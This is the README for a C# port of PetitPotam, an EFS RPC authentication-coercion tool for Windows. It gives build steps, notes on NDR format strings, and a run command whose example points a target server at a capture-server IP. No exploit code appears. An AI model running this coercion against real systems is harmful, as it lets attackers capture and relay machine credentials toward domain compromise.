# PetitPotam C# (.NET 4.7.2)

C# port of [PetitPotam](https://github.com/topotam/PetitPotam) (EFS RPC coercion). Same usage and behavior as the original C++ version.

## Build

- **Visual Studio**: Open `PetitPotam.sln` (in the parent folder). Build the **PetitPotam.CSharp** project. No native stub DLL is required at runtime; EFS RPC is implemented in C# via `NdrClientCall2` (rpcrt4.dll) and embedded NDR format strings.
- **C# only**: `msbuild PetitPotam.CSharp.csproj /p:Configuration=Debug`. The executable is self-contained (plus .NET Framework and Windows RPC).

## Run

```
PetitPotam.exe <captureServerIP> <targetServerIP> <EFS-API-to-use>
```

Example: `PetitPotam.exe 192.168.1.100 192.168.1.50 1`

The executable is 32-bit (x86). **No native stub DLL is required**; the app is fully .NET (plus rpcrt4.dll for RPC).

## Regenerating format strings (optional)

The EFS NDR type and proc format strings are embedded as `EfsTypeFormat.bin` and `EfsProcFormat.bin`. To regenerate them (e.g. after changing the MIDL stub source): build the **PetitPotam.EfsStub** project (Win32), then run `Tools\bin\Debug\ExtractEfsFormatStrings.exe` with arguments `<outputDir>` (e.g. the PetitPotam.CSharp folder) and `<dllDir>` (e.g. `PetitPotam.CSharp\bin\Debug` where the stub DLL was built).

## Requirements

- .NET Framework 4.7.2
- Windows (uses Windows RPC and EFS RPC)
